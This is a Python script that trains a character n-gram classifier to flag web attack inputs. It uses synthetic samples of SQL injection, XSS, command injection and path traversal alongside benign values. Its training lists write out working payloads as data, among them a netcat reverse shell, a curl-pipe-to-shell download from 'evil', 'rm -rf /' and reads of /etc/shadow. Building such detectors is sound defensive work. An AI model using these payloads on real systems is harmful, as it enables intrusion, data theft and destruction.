import random, joblib
from urllib.parse import unquote_plus
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.linear_model import LogisticRegression
from sklearn.pipeline import Pipeline
from sklearn.model_selection import train_test_split
from sklearn.metrics import classification_report

random.seed(42)
names = ["admin", "john", "alice", "bob", "test", "mohamed", "anas", "sara", "user1"]
words = ["laptop", "shoes", "book", "phone", "carte", "credit", "epargne", "assurance"]
data = []

for _ in range(500):
    data += [(str(random.randint(1, 2000)), "benign"), (random.choice(names), "benign"),
             (f"page={random.randint(1, 50)}", "benign"), (f"q={random.choice(words)}", "benign")]

sqli = ["1' OR '1'='1", "1' OR 1=1 -- -", "' OR 'x'='x", "admin' --", "' OR ''='",
        "1' UNION SELECT user, password FROM users -- -", "1'; DROP TABLE users -- -",
        "' OR 1=1#", "1' AND 1=1 -- ", "1' UNION SELECT NULL, version() -- -"]
cols = ["user", "password", "email"]; tbls = ["users", "admin", "accounts"]
for _ in range(400):
    data += [(random.choice(sqli), "sqli"),
             (f"1' UNION SELECT {random.choice(cols)} FROM {random.choice(tbls)} -- -", "sqli")]

xss = ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "\"><svg onload=alert(1)>",
       "<body onload=alert('xss')>", "javascript:alert(document.cookie)", "<iframe src=javascript:alert(1)>",
       "<script>document.location='http://evil'</script>", "'><script>alert(String.fromCharCode(88))</script>"]
for _ in range(600):
    data += [(random.choice(xss), "xss")]

cmdi = ["; cat /etc/passwd", "| whoami", "&& id", "$(uname -a)", "`cat /etc/shadow`", "; rm -rf /",
        "| nc -e /bin/sh 10.0.0.1 4444", "; ping -c 1 evil.com", "&& curl http://evil/x.sh | sh", "; ls -la /"]
for _ in range(600):
    data += [(random.choice(cmdi), "cmdi")]

trav = ["../../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd", "....//....//etc/passwd",
        "../../windows/win.ini", "../../../etc/shadow", "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "../../../../../../etc/hosts", "..\\..\\..\\windows\\system32"]
for _ in range(600):
    data += [(random.choice(trav), "traversal")]

X = [unquote_plus(t) for t, _ in data]
y = [lbl for _, lbl in data]
Xtr, Xte, ytr, yte = train_test_split(X, y, test_size=0.2, stratify=y, random_state=42)
pipe = Pipeline([("tfidf", TfidfVectorizer(analyzer="char", ngram_range=(1, 3))),
                 ("clf", LogisticRegression(max_iter=2000))])
pipe.fit(Xtr, ytr)
print(classification_report(yte, pipe.predict(Xte)))
joblib.dump(pipe, "web_model.pkl")
print("Saved web_model.pkl")